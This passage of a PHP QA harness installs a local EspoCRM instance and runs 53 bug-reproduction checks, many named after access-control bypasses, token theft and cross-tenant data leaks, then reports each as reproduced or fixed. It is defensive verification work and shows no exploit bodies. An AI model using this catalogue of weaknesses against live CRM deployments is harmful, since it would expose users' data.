            $vc1aContact['forbidden'] ? 'Y' : 'N',
            $vc1aContact['leakedName'] ? 'Y' : 'N',
            $vc1bBypassed ? 'REPRO' : 'BLOCKED',
            $vc1bHasBothDupEntries ? 'Y' : 'N',
            $vc1bLeakedAccountName ? 'Y' : 'N',
            $vc1bLeakedContactName ? 'Y' : 'N',
            $vc2Bypassed ? 'REPRO' : 'BLOCKED',
            $vc2ThrewConflict ? 'Y' : 'N',
            $vc2Converted ? 'Y' : 'N',
        ),
        'evidence' => [
            'aclSanityOk' => $aclSanityOk,
            'paControlOk' => $paControlOk,
            'pb1ControlOk' => $pb1ControlOk,
            'pb2ControlOk' => $pb2ControlOk,
            'pb3ControlOk' => $pb3ControlOk,
            'pcControlOk' => $pcControlOk,
            'va1' => ['created' => $resVA1->getCountCreated(), 'error' => $resVA1->getCountError(), 'duplicate' => $resVA1->getCountDuplicate(), 'bypassed' => $va1Bypassed],
            'va2' => ['created' => $resVA2->getCountCreated(), 'error' => $resVA2->getCountError(), 'duplicate' => $resVA2->getCountDuplicate(), 'bypassed' => $va2Bypassed],
            'vb1a' => $vb1a,
            'vb1b' => $vb1b,
            'vb2' => $vb2,
            'vb3' => $vb3,
            'vc1aAccount' => $vc1aAccount,
            'vc1aContact' => $vc1aContact,
            'vc1b' => [
                'conflict' => $vc1bThrewConflict,
                'forbidden' => $vc1bThrewForbidden,
                'hasBothDupEntries' => $vc1bHasBothDupEntries,
                'leakedAccountName' => $vc1bLeakedAccountName,
                'leakedContactName' => $vc1bLeakedContactName,
                'bypassed' => $vc1bBypassed,
            ],
            'vc2' => ['conflict' => $vc2ThrewConflict, 'forbidden' => $vc2ThrewForbidden, 'converted' => $vc2Converted, 'leakedTarget' => $vc2LeakedTarget, 'bypassed' => $vc2Bypassed],
        ],
        'sourceFile' => $sourceFile,
    ];
}

$startedAt = hrtime(true);
ob_start();

$options = getopt('', [
    'target-dir:',
    'db-host:',
    'db-port:',
    'db-name:',
    'db-user:',
    'db-password:',
    'db-platform:',
    'site-url:',
    'admin-user:',
    'admin-password:',
    'only:',
    'skip-install',
]);

if (!is_array($options)) {
    $options = [];
}

$targetDir = reproGetOpt($options, 'target-dir');
$dbHost = reproGetOpt($options, 'db-host', '127.0.0.1');
$dbPort = reproGetOpt($options, 'db-port', '3307');
$dbName = reproGetOpt($options, 'db-name', 'espocrm_qa_repro');
$dbUser = reproGetOpt($options, 'db-user', 'root');
$dbPlatform = reproGetOpt($options, 'db-platform', 'Mysql');
$siteUrl = reproGetOpt($options, 'site-url', 'http://127.0.0.1:8081');
$adminUser = reproGetOpt($options, 'admin-user', 'admin');
$onlyRaw = reproGetOpt($options, 'only');
$skipInstall = array_key_exists('skip-install', $options);

$cliArgv = $_SERVER['argv'] ?? [];
if (!is_array($cliArgv)) {
    $cliArgv = [];
}

$dbPassword = '';
if (isset($options['db-password']) && is_string($options['db-password'])) {
    $dbPassword = $options['db-password'];
} elseif (in_array('--db-password=', $cliArgv, true)) {
    // PHP getopt() with ':' omits an explicit '--db-password=' empty value; honor it over env fallback.
    $dbPassword = '';
} elseif (getenv('ESPO_QA_DB_PASSWORD') !== false) {
    $dbPassword = (string) getenv('ESPO_QA_DB_PASSWORD');
}

$adminPassword = 'QaRepro123!';
if (isset($options['admin-password']) && is_string($options['admin-password']) && $options['admin-password'] !== '') {
    $adminPassword = $options['admin-password'];
} elseif (getenv('ESPO_QA_ADMIN_PASSWORD') !== false && (string) getenv('ESPO_QA_ADMIN_PASSWORD') !== '') {
    $adminPassword = (string) getenv('ESPO_QA_ADMIN_PASSWORD');
}

try {
    // Fail fast on unknown --only bug IDs before touching filesystem, Installer, or MariaDB.
    $selectedIds = ALL_BUG_IDS;
    if ($onlyRaw !== '') {
        $requested = array_values(array_filter(
            array_map('trim', explode(',', $onlyRaw)),
            static fn (string $id): bool => $id !== ''
        ));

        if ($requested === []) {
            throw new InvalidArgumentException(
                sprintf('Empty --only filter. Available: %s', implode(', ', ALL_BUG_IDS))
            );
        }

        foreach ($requested as $reqId) {
            if (!in_array($reqId, ALL_BUG_IDS, true)) {
                throw new InvalidArgumentException(
                    sprintf("Unknown bug ID '%s'. Available: %s", $reqId, implode(', ', ALL_BUG_IDS))
                );
            }
        }

        $selectedIds = array_values(array_unique($requested));
    }

    if ($targetDir === '') {
        throw new InvalidArgumentException('Missing required --target-dir=<path> argument.');
    }

    $realTargetDir = realpath($targetDir);
    if ($realTargetDir === false || !is_dir($realTargetDir)) {
        throw new RuntimeException("Target directory does not exist: {$targetDir}");
    }

    $bootstrapPath = $realTargetDir . DIRECTORY_SEPARATOR . 'bootstrap.php';
    $installerPath = $realTargetDir . DIRECTORY_SEPARATOR . 'install'
        . DIRECTORY_SEPARATOR . 'core' . DIRECTORY_SEPARATOR . 'Installer.php';

    if (!is_file($bootstrapPath)) {
        throw new RuntimeException("bootstrap.php not found in target directory: {$realTargetDir}");
    }
    if (!$skipInstall && !is_file($installerPath)) {
        throw new RuntimeException("install/core/Installer.php not found in target directory: {$realTargetDir}");
    }

    foreach (['REQUEST_METHOD', 'REMOTE_ADDR', 'SERVER_NAME', 'SERVER_PORT', 'REQUEST_URI', 'HTTPS'] as $serverKey) {
        if (!array_key_exists($serverKey, $_SERVER)) {
            $_SERVER[$serverKey] = '';
        }
    }

    chdir($realTargetDir);
    set_include_path($realTargetDir);

    require_once $bootstrapPath;

    $applicationParams = new ApplicationParams(noErrorHandler: true);

    if (!$skipInstall) {
        require_once $installerPath;

        $databaseParams = [
            'platform' => $dbPlatform,
            'host' => $dbHost,
            'port' => $dbPort,
            'charset' => 'utf8mb4',
            'dbname' => $dbName,
            'user' => $dbUser,
            'password' => $dbPassword,
        ];

        $installerClass = 'Installer';
        if (!class_exists($installerClass)) {
            throw new RuntimeException('Installer class was not loaded from install/core/Installer.php.');
        }

        $installer = new $installerClass($applicationParams);

        if (!is_object($installer)
            || !method_exists($installer, 'checkDatabaseConnection')
            || !method_exists($installer, 'saveData')
            || !method_exists($installer, 'saveConfig')
        ) {
            throw new RuntimeException('Loaded Installer class does not expose expected setup methods.');
        }

        $installer->checkDatabaseConnection($databaseParams, true);

        if (!$installer->saveData([
            'database' => $databaseParams,
            'language' => 'en_US',
            'siteUrl' => $siteUrl,
            'theme' => 'Espo',
        ])) {
            throw new RuntimeException('Installer::saveData() returned false.');
        }

        if (!$installer->saveConfig([
            'timeZone' => 'UTC',
            'language' => 'en_US',
            'siteUrl' => $siteUrl,
        ])) {
            throw new RuntimeException('Installer::saveConfig() returned false.');
        }

        // Reload Installer so its container picks up newly persisted database config.
        $installerReloaded = new $installerClass($applicationParams);

        if (!is_object($installerReloaded)
            || !method_exists($installerReloaded, 'rebuild')
            || !method_exists($installerReloaded, 'createUser')
            || !method_exists($installerReloaded, 'setSuccess')
        ) {
            throw new RuntimeException('Reloaded Installer class does not expose expected finalize methods.');
        }

        $installerReloaded->rebuild();

        if (!$installerReloaded->createUser($adminUser, $adminPassword)) {
            throw new RuntimeException("Installer::createUser('{$adminUser}') returned false.");
        }

        $installerReloaded->setSuccess();
    }

    $setupApp = new Application($applicationParams);
    if (!$setupApp->isInstalled()) {
        throw new RuntimeException('Application::isInstalled() returned false.');
    }
    $setupApp->setupSystemUser();

    /** @var Config $rootConfig */
    $rootConfig = $setupApp->getContainer()->getByClass(Config::class);
    $espoVersion = (string) ($rootConfig->get('version') ?? '');

    /** @var array<string, callable(): array<string, mixed>> $allRunners */
    $allRunners = [
        BUG_01_ID => static fn (): array => runBug01TimezoneAllDayDateFilter($setupApp, $applicationParams),
        BUG_02_ID => static fn (): array => runBug02WorkingTimeCoupledDoubleBug($setupApp),
        BUG_03_ID => static fn (): array => runBug03Email2faFinalAttemptOffByOne($setupApp),
        BUG_04_ID => static fn (): array => runBug04EmailSentFolderGroupTrashColumn($setupApp, $applicationParams),
        BUG_05_ID => static fn (): array => runBug05TargetListCancelOptOutWrongHookName(
            $setupApp,
            $applicationParams,
            $realTargetDir,
            $adminUser,
            $adminPassword,
        ),
        BUG_06_ID => static fn (): array => runBug06ImportAclBypass($setupApp, $applicationParams),
        BUG_07_ID => static fn (): array => runBug07ImportServiceRevertDeleteAcl($setupApp, $applicationParams, $adminUser),
        BUG_08_ID => static fn (): array => runBug08ExportJobDeactivatedUserAcl($setupApp, $applicationParams),
        BUG_09_ID => static fn (): array => runBug09AccountDeleteContactDanglingFk(
            $applicationParams,
            $adminUser,
            $adminPassword,
        ),
        BUG_10_ID => static fn (): array => runBug10AuthTokenControlAndVsOr($setupApp, $applicationParams, $adminUser),
        BUG_11_ID => static fn (): array => runBug11QueueDedupWipesAllPending($setupApp),
        BUG_12_ID => static fn (): array => runBug12MassActionIdleBypassAndInactiveUser(
            $setupApp,
            $applicationParams,
            $adminUser,
            $adminPassword,
        ),
        BUG_13_ID => static fn (): array => runBug13TeamDeleteRestoreStaleAclCache(
            $setupApp,
            $applicationParams,
            $adminUser,
            $adminPassword,
        ),
        BUG_14_ID => static fn (): array => runBug14UserDeleteRestore2faWiped(
            $setupApp,
            $applicationParams,
            $adminUser,
            $adminPassword,
        ),
        BUG_15_ID => static fn (): array => runBug15WebhookDeactivatedApiUserExfil(
            $setupApp,
            $applicationParams,
            $adminUser,
            $adminPassword,
        ),
        BUG_16_ID => static fn (): array => runBug16RemindersDeactivatedAndRevokedAclLeak(
            $setupApp,
            $applicationParams,
        ),
        BUG_17_ID => static fn (): array => runBug17EmailPhoneScalarWipeAndAclBypass(
            $setupApp,
            $applicationParams,
            $adminUser,
            $adminPassword,
        ),
        BUG_18_ID => static fn (): array => runBug18LinkCheckParentTypeChangeBypass(
            $setupApp,
            $applicationParams,
        ),
        BUG_19_ID => static fn (): array => runBug19PipelineCascadeRestoreOrderAndCache(
            $setupApp,
            $applicationParams,
            $adminUser,
            $adminPassword,
        ),
        BUG_20_ID => static fn (): array => runBug20ImportRunIdleCreatedBySystem(
            $setupApp,
            $applicationParams,
        ),
        BUG_21_ID => static fn (): array => runBug21ScheduledEmailsDeactivatedAndSystemModifier(
            $setupApp,
            $applicationParams,
        ),
        BUG_22_ID => static fn (): array => runBug22EmailNotificationsDeactivatedAndRevokedAclLeak(
            $setupApp,
            $applicationParams,
            $adminUser,
            $adminPassword,
        ),
        BUG_23_ID => static fn (): array => runBug23AssignmentNotificationDeactivatedAndFieldAclLeak(
            $setupApp,
            $applicationParams,
            $adminUser,
            $adminPassword,
        ),
        BUG_24_ID => static fn (): array => runBug24MassEmailAclBypassAndForbiddenFieldExfil(
            $setupApp,
            $applicationParams,
        ),
        BUG_25_ID => static fn (): array => runBug25ControlFollowersPortalSkipCrossTenantLeak(
            $setupApp,
            $applicationParams,
            $adminUser,
            $adminPassword,
        ),
        BUG_26_ID => static fn (): array => runBug26SendAccessInfoOverwritesInactiveOrApiPassword(
            $setupApp,
            $applicationParams,
        ),
        BUG_27_ID => static fn (): array => runBug27PasswordChangeLeavesOAuthTokensActive(
            $setupApp,
            $applicationParams,
            $adminUser,
            $adminPassword,
        ),
        BUG_28_ID => static fn (): array => runBug28OAuthRefreshAndDeactivationTokenRetention(
            $setupApp,
            $applicationParams,
            $adminUser,
            $adminPassword,
        ),
        BUG_29_ID => static fn (): array => runBug29PasswordRecoveryAcceptsDeactivatedDisabledExpired(
            $setupApp,
            $applicationParams,
            $adminUser,
            $adminPassword,
        ),
        BUG_30_ID => static fn (): array => runBug30UserSecuritySkipsAdminPasswordAndSuperAdmin2fa(
            $setupApp,
            $applicationParams,
        ),
        BUG_31_ID => static fn (): array => runBug31ActivitiesUpcomingCrossUserAclBypass(
            $setupApp,
            $applicationParams,
        ),
        BUG_32_ID => static fn (): array => runBug32MergeLinksBypassAclAndPortalCrossTenant(
            $setupApp,
            $applicationParams,
        ),
        BUG_33_ID => static fn (): array => runBug33MeetingCallGetAttendeesSwappedAclArgs(
            $setupApp,
            $applicationParams,
        ),
        BUG_34_ID => static fn (): array => runBug34FullTextAndGlobalSearchBypassFieldReadAcl(
            $setupApp,
            $applicationParams,
        ),
        BUG_35_ID => static fn (): array => runBug35UserStreamCrossUserAndOwnAclBypass(
            $setupApp,
            $applicationParams,
        ),
        BUG_36_ID => static fn (): array => runBug36GlobalStreamLeaksReadNoRelatedAndEmails(
            $setupApp,
            $applicationParams,
        ),
        BUG_37_ID => static fn (): array => runBug37PortalNoteCreateStreamNoBypass(
            $setupApp,
            $applicationParams,
        ),
        BUG_38_ID => static fn (): array => runBug38LeadConvertHijacksUnrelatedActivitiesAndEditNoAcl(
            $setupApp,
            $applicationParams,
        ),
        BUG_39_ID => static fn (): array => runBug39LinkCheckColumnsBypassAndReadOnlyColumns(
            $setupApp,
            $applicationParams,
        ),
        BUG_40_ID => static fn (): array => runBug40BatchSpAPortalAclAvatarBusyRangesWsSendTest(
            $setupApp,
            $applicationParams,
            $adminUser,
            $adminPassword,
        ),
        BUG_41_ID => static fn (): array => runBug41PortalNotificationLiveNoteAndAttachmentAclBypass(
            $setupApp,
            $applicationParams,
            $adminUser,
            $adminPassword,
        ),
        BUG_42_ID => static fn (): array => runBug42ScheduledEmailImpersonationBypass(
            $setupApp,
            $applicationParams,
        ),
        BUG_43_ID => static fn (): array => runBug43CurrencyConvertScientificNegativeAndMassContinue(
            $setupApp,
            $applicationParams,
            $adminUser,
            $adminPassword,
        ),
        BUG_44_ID => static fn (): array => runBug44PreferencesBodyIdCrossUserOverwrite(
            $setupApp,
            $applicationParams,
        ),
        BUG_45_ID => static fn (): array => runBug45WhereDottedRelationAclAndFieldBypass(
            $setupApp,
            $applicationParams,
            $adminUser,
        ),
        BUG_46_ID => static fn (): array => runBug46ImportEmlSecretParentAndAclBypass(
            $setupApp,
            $applicationParams,
            $adminUser,
        ),
        BUG_47_ID => static fn (): array => runBug47NoteExportListAndPortalAclBypass(
            $setupApp,
            $applicationParams,
        ),
        BUG_48_ID => static fn (): array => runBug48EmailAttachmentMutationAndLinkAclBypass(
            $setupApp,
            $applicationParams,
        ),
        BUG_49_ID => static fn (): array => runBug49ExternalAccountIntegrationAclAndTokenTheft(
            $setupApp,
            $applicationParams,
        ),
        BUG_50_ID => static fn (): array => runBug50DashboardTemplateScopedAdminAclBypass(
            $setupApp,
            $applicationParams,
        ),
        BUG_51_ID => static fn (): array => runBug51UploadUrlRawFilenameCopyDompdfAndVarcharOverflow(
            $setupApp,
            $applicationParams,
            $adminUser,
            $adminPassword,
        ),
        BUG_52_ID => static fn (): array => runBug52DataPrivacyErasorCompositeFieldEditAclBypass(
            $setupApp,
            $applicationParams,
        ),
        BUG_53_ID => static fn (): array => runBug53DuplicateCheckAclBypassAndReadNoExfil(
            $setupApp,
            $applicationParams,
        ),
    ];

    $results = [];
    $reproducedCount = 0;
    $fixedCount = 0;
    $errorCount = 0;

    foreach ($selectedIds as $bugId) {
        $bugStart = hrtime(true);
        $baselineIds = null;

        try {
            $baselineIds = reproSnapshotBaselineIds($setupApp);
            $result = ($allRunners[$bugId])();
            $result['elapsedMs'] = (int) round((hrtime(true) - $bugStart) / 1_000_000);
        } catch (Throwable $bugException) {
            $result = [
                'bugId' => $bugId,
                'status' => 'ERROR',
                'expected' => 'Clean execution producing REPRODUCED or FIXED verdict.',
                'actual' => sprintf(
                    '%s: %s (%s:%d)',
                    get_class($bugException),
                    $bugException->getMessage(),
                    $bugException->getFile(),
                    $bugException->getLine(),
                ),
                'evidence' => [
                    'exception' => get_class($bugException),
                    'message' => $bugException->getMessage(),
                    'file' => $bugException->getFile(),
                    'line' => $bugException->getLine(),
                ],
                'sourceFile' => BUG_SOURCE_FILES[$bugId] ?? '',
                'elapsedMs' => (int) round((hrtime(true) - $bugStart) / 1_000_000),
            ];
        } finally {
            if ($baselineIds !== null) {
                try {
                    reproSweepNewEntities($setupApp, $baselineIds);
                } catch (Throwable $sweepException) {
                    $sweepMsg = sprintf(
                        'Post-bug sweep failed (%s): %s (%s:%d)',
                        get_class($sweepException),
                        $sweepException->getMessage(),
                        $sweepException->getFile(),
                        $sweepException->getLine(),
                    );
                    $result['status'] = 'ERROR';
                    $result['actual'] = (isset($result['actual']) && is_string($result['actual'])
                        ? $result['actual'] . ' | '
                        : '') . $sweepMsg;
                    if (!isset($result['evidence']) || !is_array($result['evidence'])) {
                        $result['evidence'] = [];
                    }
                    $result['evidence']['sweepError'] = $sweepMsg;
                }
            }
        }

        $status = (string) ($result['status'] ?? 'ERROR');
        if ($status === 'REPRODUCED') {
            $reproducedCount++;
        } elseif ($status === 'FIXED') {
            $fixedCount++;
        } else {
            $errorCount++;
        }

        $results[] = $result;
    }

    $allClean = $errorCount === 0 && count($results) > 0;

    reproEmitJsonAndExit([
        'ok' => $allClean,
        'timestamp' => (new DateTimeImmutable('now', new DateTimeZone('UTC')))->format(DateTimeInterface::ATOM),
        'espoVersion' => $espoVersion,
        'phpVersion' => PHP_VERSION,
        'database' => $dbName,
        'targetDir' => $realTargetDir,
        'summary' => [
            'total' => count($results),
            'reproduced' => $reproducedCount,
            'fixed' => $fixedCount,
            'errors' => $errorCount,
        ],
        'results' => $results,
    ], $allClean ? 0 : 1, $startedAt);
} catch (Throwable $e) {
    fwrite(
        STDERR,
        sprintf("[verify-live-bugs.php] %s: %s (%s:%d)\n", get_class($e), $e->getMessage(), $e->getFile(), $e->getLine())
    );

    reproEmitJsonAndExit([
        'ok' => false,
        'timestamp' => (new DateTimeImmutable('now', new DateTimeZone('UTC')))->format(DateTimeInterface::ATOM),
        'espoVersion' => null,
        'phpVersion' => PHP_VERSION,
        'database' => $dbName,
        'targetDir' => $targetDir,
        'error' => $e->getMessage(),
        'exception' => get_class($e),
        'file' => $e->getFile(),
        'line' => $e->getLine(),
        'summary' => [
            'total' => 0,
            'reproduced' => 0,
            'fixed' => 0,
            'errors' => 1,
        ],
        'results' => [],
    ], 1, $startedAt);
}
